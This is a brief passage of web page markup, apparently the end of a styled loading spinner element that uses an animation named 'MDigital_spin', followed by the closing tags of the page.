margin-top: 5px !important; margin-right: 5px !important; top: calc(50% - 24px) !important; left: calc(50% - 24px) !important; position: relative !important; animation: 1s linear 0s infinite normal none running MDigital_spin !important;"></div></div></div></div></span>

</body></html>